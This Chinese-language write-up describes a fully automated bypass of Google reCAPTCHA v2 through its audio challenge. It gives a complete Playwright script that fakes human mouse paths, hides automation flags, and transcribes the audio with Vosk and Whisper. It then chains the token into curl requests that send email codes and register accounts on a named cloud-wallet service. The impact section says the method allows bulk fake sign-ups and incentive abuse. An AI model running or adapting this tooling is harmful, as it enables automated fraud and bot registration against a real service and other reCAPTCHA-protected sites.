# Google reCAPTCHA v2 音频挑战全自动绕过

适用面：任何使用 reCAPTCHA v2（非 enterprise）保护的发码/注册/登录接口。本案例把绕过结果落到「邮箱验证码 → 注册」全链路。

## 0. 判定与前置

```
# 页面里找 sitekey
curl -s https://<TARGET>/ | grep -oE 'data-sitekey="[^"]+"|sitekey:.{0,60}'
# 出现 anchor iframe（title="reCAPTCHA", src=/recaptcha/api2/anchor）即 v2
```
- 资源域名：www.recaptcha.net（国内可达）/ www.google.com/recaptcha/* / *.gstatic.com
- 必需：真实 Chrome（headful 或 Xvfb）、Playwright、vosk `vosk-model-en-us-0.22-lgraph`、faster-whisper `tiny.en`

## 1. 最小页（同源 route-fulfill）

在目标 origin 上把顶层文档替换成只有控件的页面，避免 SPA 的脚本/请求干扰；只放行 verify 域，其余请求 abort。

```html
<!doctype html><html><head><meta charset="utf-8"></head>
<body style="margin:0;background:#fff">
<div id="mw-rc" style="margin:120px 120px"></div>
<script>
window.__token='';
function __rcb(){ window.__wid = grecaptcha.render('mw-rc',{sitekey:'<SITEKEY>',theme:'light',size:'normal',
  callback:function(t){window.__token=t;}, 'error-callback':function(){window.__token='';},
  'expired-callback':function(){window.__token='';}}); window.__rendered=1; }
</script>
<script src="https://www.recaptcha.net/recaptcha/api.js?onload=__rcb&render=explicit&hl=en" async defer></script>
</body></html>
```

## 2. 求解脚本（节选，完整逻辑）

```python
import os, json, time, base64, re, array, random
from playwright.sync_api import sync_playwright

TARGET   = 'https://cloud.mathwallet.org'
SITEKEY  = '6LcQ9XAgAAAAABgn_cylXvCB6rYbfmR3w9gWaRm2'
PROXY    = 'http://127.0.0.1:18139'      # 按环境改；直连则去掉 proxy
VOSK_LG  = './vosk-model-en-us-0.22-lgraph'
FW_MODEL = './fw-tiny.en'
ALLOWED  = ('www.recaptcha.net', 'recaptcha.net', 'gstatic.com', 'www.google.com')
PAGE_HTML = open('minpage.html').read()  # 上面的 html，替换 sitekey

DIGIT_GRAMMAR = '["zero one two three four five six seven eight nine oh double"]'

def allow(u):
    if u.startswith(('data:', 'blob:', 'about:')): return True
    host = u.split('/', 3)[2].split('@')[-1].split(':')[0].lower()
    if host == 'www.google.com': return '/recaptcha/' in u
    return host == TARGET.split('/')[2] or any(host == d or host.endswith('.' + d) for d in ALLOWED)

DECODE_JS = r"""
async (b64) => {
  const raw = atob(b64); const u8 = new Uint8Array(raw.length);
  for (let i=0;i<raw.length;i++) u8[i]=raw.charCodeAt(i);
  const ctx = new OfflineAudioContext(1, 1, 16000);
  const ab = await ctx.decodeAudioData(u8.buffer);
  const d = ab.getChannelData(0); const out = new Int16Array(d.length);
  for (let i=0;i<d.length;i++){ let s=Math.max(-1,Math.min(1,d[i])); out[i]= s<0 ? s*0x8000 : s*0x7fff; }
  const b2 = new Uint8Array(out.buffer); let bin='';
  for (let i=0;i<b2.length;i+=0x8000) bin += String.fromCharCode.apply(null, b2.subarray(i,i+0x8000));
  return {b64: btoa(bin), n: d.length, dur: ab.duration};
}"""

FETCH_JS = r"""
async (url) => {
  const r = await fetch(url, {credentials:'include'}); if (!r.ok) return {err:'HTTP '+r.status};
  const u8 = new Uint8Array(await r.arrayBuffer()); let bin='';
  for (let i=0;i<u8.length;i+=0x8000) bin += String.fromCharCode.apply(null, u8.subarray(i,i+0x8000));
  return {b64: btoa(bin), len: u8.length, ct: r.headers.get('content-type')};
}"""

M = {}
def vosk_decode(pcm, path, grammar=None):
    from vosk import Model, KaldiRecognizer, SetLogLevel
    SetLogLevel(-1)
    if path not in M: M[path] = Model(path)
    r = KaldiRecognizer(M[path], 16000, grammar) if grammar else KaldiRecognizer(M[path], 16000)
    r.AcceptWaveform(pcm)
    return json.loads(r.FinalResult()).get('text', '')

def whisper_decode(mp3):
    from faster_whisper import WhisperModel
    if 'w' not in M: M['w'] = WhisperModel(FW_MODEL, device='cpu', compute_type='int8')
    segs, _ = M['w'].transcribe(mp3, language='en', condition_on_previous_text=False,
                                temperature=0.0, beam_size=5)
    return ' '.join(s.text.strip() for s in segs)

DIGIT_MAP = {'zero':'0','oh':'0','one':'1','two':'2','to':'2','three':'3','four':'4',
             'for':'4','five':'5','six':'6','seven':'7','eight':'8','nine':'9'}
def words_to_digits(t):
    out=[]
    for w in re.findall(r"[a-z]+|\d+", (t or '').lower()):
        if w.isdigit(): out.append(w)
        elif w in DIGIT_MAP: out.append(DIGIT_MAP[w])
    return ''.join(out)

def solve(page):
    page.goto(TARGET + '/', wait_until='domcontentloaded', timeout=45000)
    page.wait_for_function('window.__rendered === 1', timeout=30000)
    anchor = page.frame_locator("iframe[title='reCAPTCHA']").locator('#recaptcha-anchor')
    anchor.wait_for(state='visible', timeout=30000)
    box = anchor.bounding_box(); tx, ty = box['x']+box['width']/2, box['y']+box['height']/2
    sx, sy = 800, 640
    for i in range(1, 21):                       # 近似人手轨迹
        f = i/20.0
        page.mouse.move(sx+(tx-sx)*f+random.uniform(-1.5,1.5), sy+(ty-sy)*f+random.uniform(-1.5,1.5))
        page.wait_for_timeout(random.randint(15, 40))
    page.mouse.click(tx, ty)
    time.sleep(3)
    if page.evaluate('window.__token'): return page.evaluate('window.__token')   # 直接过（少见）

    bf = next((f for f in page.frames if '/recaptcha/api2/bframe' in f.url), None)
    assert bf, 'no bframe'
    bf.locator('#recaptcha-audio-button').click()
    href = bf.locator('a.rc-audiochallenge-tdownload-link').first.get_attribute('href')
    au = bf.evaluate(FETCH_JS, href)             # /recaptcha/api2/payload/audio.mp3?p=..&k=..
    raw = base64.b64decode(au['b64']); open('a.mp3','wb').write(raw)
    dec = page.evaluate(DECODE_JS, au['b64'])
    pcm = base64.b64decode(dec['b64'])

    free_lg  = vosk_decode(pcm, VOSK_LG)
    digit_lg = vosk_decode(pcm, VOSK_LG, DIGIT_GRAMMAR)
    w_free   = whisper_decode('a.mp3')
    d = words_to_digits(free_lg)
    if d and len(d) >= 4 and len(free_lg.split()) <= len(d)+2:
        ans = d                                   # 老版本：数字答案
    else:
        ans = re.sub(r'[^A-Za-z ]+', ' ', w_free or free_lg).strip().lower()   # 新版本：英文短语
    bf.locator('#audio-response').fill(ans)
    bf.locator('#recaptcha-verify-button').click()
    for _ in range(12):
        time.sleep(0.9)
        t = page.evaluate('window.__token') or ''
        if t: return t
    return ''

with sync_playwright() as p:
    ctx = p.chromium.launch_persistent_context(
        './chrome-profile', headless=False, executable_path='/usr/bin/google-chrome',
        args=['--ignore-certificate-errors','--no-first-run','--disable-blink-features=AutomationControlled',
              '--window-size=1280,900','--disable-background-networking','--disable-component-update'],
        proxy={'server': PROXY} if PROXY else None,
        viewport={'width':1280,'height':900}, locale='en-US')
    page = ctx.new_page()
    page.route('**/*', lambda r: r.fulfill(status=200, content_type='text/html; charset=utf-8', body=PAGE_HTML)
               if r.request.url.rstrip('/') == TARGET else (r.continue_() if allow(r.request.url) else r.abort()))
    token = solve(page)
    print('TOKEN', len(token), token[:60])
```

成功判据：`POST /recaptcha/api2/userverify` 返回 `)]}' ["uvresp","0cAFcWeA..."`，且 `window.__token` 非空（长度约 2.5k）。

## 3. 业务侧落地（云钱包旧网关）

```bash
# 3.1 取匿名会话
curl -s -D - -o /dev/null 'https://cloud.mathwallet.org/api/apiTools/getOssUploadPolicy?flag=kyc'
#   -> Set-Cookie: PHPSESSID=<REDACTED_SESSION>

# 3.2 发码：基线（不带 token）恒 8107；带上音频挑战解出的 token 即 success
curl -s -X POST 'https://cloud.mathwallet.org/api/apiTools/generateEmailCode?v=1.1' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -b 'PHPSESSID=<REDACTED_SESSION>' \
  --data-urlencode 'email=<disposable@example-mail>' \
  --data-urlencode 'humanCheckMode=google' \
  --data-urlencode 'humanCheckParams={"recaptcha_code":"<TOKEN>"}'
#   200 {"success":true,"data":[],"message":"Succeeded"}  ← 由 8107 变 success
#   同时一次性邮箱收到 hello@mathwallet.org 的「Verification Code」6 位码

# 3.3 注册（拿 accessToken）
curl -s -X POST 'https://cloud.mathwallet.org/api/apiUser/userReg?v=2.0' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -b 'PHPSESSID=<REDACTED_SESSION>' \
  --data-urlencode 'account=<disposable@example-mail>' \
  --data-urlencode 'verify=<6位码>'
#   200 {"success":true,"data":{"accessToken":"<REDACTED>","sessionID":"<PHPSESSID>",
#        "userData":{"ID":"637795","uID":"0C1794287044","level":0,"isKyc":0,...}}}

# 3.4 会话绑定自证（空 body 的 updateEmail 做 oracle）
curl -s -X POST 'https://cloud.mathwallet.org/api/apiUser/updateEmail?v=2.0&lang=en'
#   无 Cookie  -> {"success":false,"data":{"errCode":8005},"message":"Your session has expired..."}
#   带 Cookie  -> {"success":false,"data":{"errCode":8001},"message":"Invalid Params"}
```

## 4. 为什么要用音频挑战

- 图片挑战（9 宫格）需要物体识别模型，跨版本不稳定；
- 音频挑战是 v2 的等价无障碍通道，服务端对两种挑战签发的 token 不区分；
- 唯一门槛是 ASR：英文短语 + 4s 左右音频，tiny.en/lgraph 模型足够；
- 音频下载有 IP 维度预算，控制在一次成功内（一次成功即结束，别复测刷预算）。

## 5. 影响

发码门失效 → 任意人零成本注册接口防护验证的账号 → 用户基座污染 / KYC 与提现流程可批量铺号。若注册后还有「首充/任务/空投」类激励，可直接被规模化滥用。
